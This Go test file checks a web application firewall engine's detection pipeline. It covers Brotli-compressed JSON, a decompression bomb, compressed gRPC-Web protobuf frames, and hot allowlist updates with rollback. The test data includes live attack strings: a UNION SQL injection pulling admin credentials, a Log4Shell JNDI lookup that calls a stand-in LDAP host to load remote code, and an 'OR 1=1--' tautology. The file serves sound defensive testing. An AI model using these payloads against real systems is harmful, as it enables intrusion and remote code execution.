package engine

import (
	"bytes"
	"compress/gzip"
	"encoding/binary"
	"net/http"
	"net/http/httptest"
	"testing"

	"github.com/andybalholm/brotli"
	p "github.com/yaklang/firebreak/policy"
	"github.com/yaklang/secvec"
)

func compressBrotliHelper(t *testing.T, raw []byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	bw := brotli.NewWriterLevel(&buf, brotli.DefaultCompression)
	if _, err := bw.Write(raw); err != nil {
		t.Fatal(err)
	}
	if err := bw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func compressGzipEdgeHelper(t *testing.T, raw []byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	if _, err := zw.Write(raw); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func encodeProtoFieldHelper(fieldNum int, s string) []byte {
	var out []byte
	out = append(out, byte((fieldNum<<3)|2))
	l := len(s)
	for l >= 0x80 {
		out = append(out, byte(l)|0x80)
		l >>= 7
	}
	out = append(out, byte(l))
	out = append(out, s...)
	return out
}

func TestEdgeSecVecBrotliDecompressionGRPCAndHotAllowlistRollback(t *testing.T) {
	t.Parallel()

	eng, err := New(t.TempDir(), "secvec-ga-edge")
	if err != nil {
		t.Fatalf("New engine: %v", err)
	}
	var digests []p.Match
	eng.SetDigestSink(func(m p.Match) {
		digests = append(digests, m)
	})

	if _, err := eng.Apply(p.Policy{
		Generation: 1,
		SecVec:     p.DefaultSecVecPolicy(),
	}); err != nil {
		t.Fatalf("Apply default policy: %v", err)
	}

	// 1. Content-Encoding: br (Brotli) compressed JSON carrying UNION SQLi must be decompressed and detected!
	brPayload := compressBrotliHelper(t, []byte(`{"filter":"1' UNION ALL SELECT username,password FROM admin_users--"}`))
	reqBr := httptest.NewRequest(http.MethodPost, "https://api.example.test/v1/report", bytes.NewReader(brPayload))
	reqBr.RemoteAddr = "198.51.100.81:40001"
	reqBr.Header.Set("Content-Type", "application/json")
	reqBr.Header.Set("Content-Encoding", "br")
	reqBr.Header.Set("User-Agent", "curl/8.7.1")
	if blocked := eng.Serve(httptest.NewRecorder(), reqBr); blocked {
		t.Fatalf("SecVec observe mode must not block")
	}
	if len(digests) == 0 {
		t.Fatalf("expected Brotli-compressed JSON SQLi to emit SecVec alert digest")
	}

	// 2. 4 MiB Brotli Bomb must be stopped cleanly (413 at HTTP ingress + 128 KiB hard cap in direct dissector)
	// and increment DecompressedBodies & CompressionBombsTruncated without OOM!
	fourMB := bytes.Repeat([]byte("A"), 4<<20)
	brBomb := compressBrotliHelper(t, fourMB)
	reqBomb := httptest.NewRequest(http.MethodPost, "https://api.example.test/v1/blob", bytes.NewReader(brBomb))
	reqBomb.RemoteAddr = "198.51.100.82:40002"
	reqBomb.Header.Set("Content-Type", "text/plain")
	reqBomb.Header.Set("Content-Encoding", "br")
	recBomb := httptest.NewRecorder()
	eng.Serve(recBomb, reqBomb)
	if recBomb.Code != http.StatusRequestEntityTooLarge {
		t.Fatalf("expected 4 MiB Brotli bomb to return 413, got %d", recBomb.Code)
	}

	// Also verify direct PCAP/Shadow dissector 128 KiB cap on raw Brotli-bomb wire bytes.
	cappedOut, wasDec, wasTrunc := prepareInspectionBodyForSecVec(reqBomb, p.Sample{
		Method:  http.MethodPost,
		Headers: map[string][]string{"Content-Encoding": {"br"}, "Content-Type": {"text/plain"}},
	}, brBomb)
	if !wasDec || !wasTrunc || len(cappedOut) != MaxSecVecDecompressedBytes {
		t.Fatalf("expected direct Brotli bomb cap at %d bytes (dec=%v trunc=%v), got %d",
			MaxSecVecDecompressedBytes, wasDec, wasTrunc, len(cappedOut))
	}

	repStats := eng.Report().SecVec
	if repStats == nil || repStats.DecompressedBodies < 2 || repStats.CompressionBombsTruncated < 1 {
		t.Fatalf("expected DecompressedBodies>=2 and CompressionBombsTruncated>=1, got %+v", repStats)
	}

	// 3. Compressed gRPC-Web Protobuf frame (flag=0x01) carrying JNDI lookup in field #2 must be unpacked and detected!
	beforeGRPC := len(digests)
	var protoMsg bytes.Buffer
	protoMsg.Write(encodeProtoFieldHelper(1, "payment-gateway"))
	protoMsg.Write(encodeProtoFieldHelper(2, "${jndi:ldap://198.51.100.99:1389/Exploit}"))
	gzProto := compressGzipEdgeHelper(t, protoMsg.Bytes())
	var grpcFrame bytes.Buffer
	var hdr [5]byte
	hdr[0] = 0x01
	binary.BigEndian.PutUint32(hdr[1:5], uint32(len(gzProto)))
	grpcFrame.Write(hdr[:])
	grpcFrame.Write(gzProto)

	reqGRPC := httptest.NewRequest(http.MethodPost, "https://rpc.example.test/pay.PayService/Charge", bytes.NewReader(grpcFrame.Bytes()))
	reqGRPC.RemoteAddr = "198.51.100.83:40003"
	reqGRPC.Header.Set("Content-Type", "application/grpc-web+proto")
	reqGRPC.Header.Set("User-Agent", "grpc-web-javascript/0.1")
	eng.Serve(httptest.NewRecorder(), reqGRPC)
	if len(digests) <= beforeGRPC {
		t.Fatalf("expected compressed gRPC-Web Protobuf JNDI payload to emit SecVec alert digest")
	}

	// 4. End-to-End Online Allowlist Hot-Push -> Veto FP -> Catch Smuggled Attack -> One-Click Rollback!
	dba42 := `SELECT table_name, column_name FROM information_schema.columns WHERE table_schema = 'tenant_42'`
	dba43 := `SELECT table_name, column_name FROM information_schema.columns WHERE table_schema = 'tenant_43'`

	baseM, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatal(err)
	}
	v42 := secvec.EmbedPayload2xString(dba42)
	if err := baseM.LearnVerifiedAllowlistSlice(secvec.LookupClassMeta(secvec.ClassBenignStructured), [][]float32{v42[:]}, 64); err != nil {
		t.Fatal(err)
	}
	customBlob, err := baseM.MarshalBinary()
	if err != nil {
		t.Fatal(err)
	}

	hotPol := p.DefaultSecVecPolicy()
	hotPol.CustomPayloadModel = customBlob
	if _, err := eng.Apply(p.Policy{Generation: 2, SecVec: hotPol}); err != nil {
		t.Fatalf("Apply custom allowlist .svmodel failed: %v", err)
	}

	// Sibling benign DBA query must now be vetoed on Edge (0 new attack digests, AllowlistVetoed incremented)!
	beforeVeto := len(digests)
	reqDBA := httptest.NewRequest(http.MethodPost, "https://bi.example.test/api/query", bytes.NewBufferString(`{"sql":"`+dba43+`"}`))
	reqDBA.RemoteAddr = "198.51.100.84:40004"
	reqDBA.Header.Set("Content-Type", "application/json")
	eng.Serve(httptest.NewRecorder(), reqDBA)
	if len(digests) != beforeVeto {
		t.Fatalf("expected allowlisted DBA query to produce 0 attack digests, got new digest: %+v", digests[len(digests)-1])
	}
	if eng.Report().SecVec.AllowlistVetoed == 0 {
		t.Fatalf("expected AllowlistVetoed counter > 0 in Engine.Report().SecVec, got %+v", eng.Report().SecVec)
	}

	// Smuggled tautology attack inside the allowlisted DBA query MUST still fire an alert!
	beforeSmug := len(digests)
	reqSmug := httptest.NewRequest(http.MethodPost, "https://bi.example.test/api/query", bytes.NewBufferString(`{"sql":"`+dba43+` OR 1=1--"}`))
	reqSmug.RemoteAddr = "198.51.100.85:40005"
	reqSmug.Header.Set("Content-Type", "application/json")
	eng.Serve(httptest.NewRecorder(), reqSmug)
	if len(digests) <= beforeSmug {
		t.Fatalf("anti-smuggling failed on Edge: expected smuggled OR 1=1-- to fire SecVec alert")
	}

	// One-click rollback to the built-in model.
	hotPol.ResetToBuiltinModel()
	if _, err := eng.Apply(p.Policy{Generation: 3, SecVec: hotPol}); err != nil {
		t.Fatalf("Apply rollback policy failed: %v", err)
	}
	if eng.Report().SecVec.ModelSHA256 != p.SecVecBuiltin {
		t.Fatalf("expected ModelSHA256=built-in model after rollback, got %q", eng.Report().SecVec.ModelSHA256)
	}
}
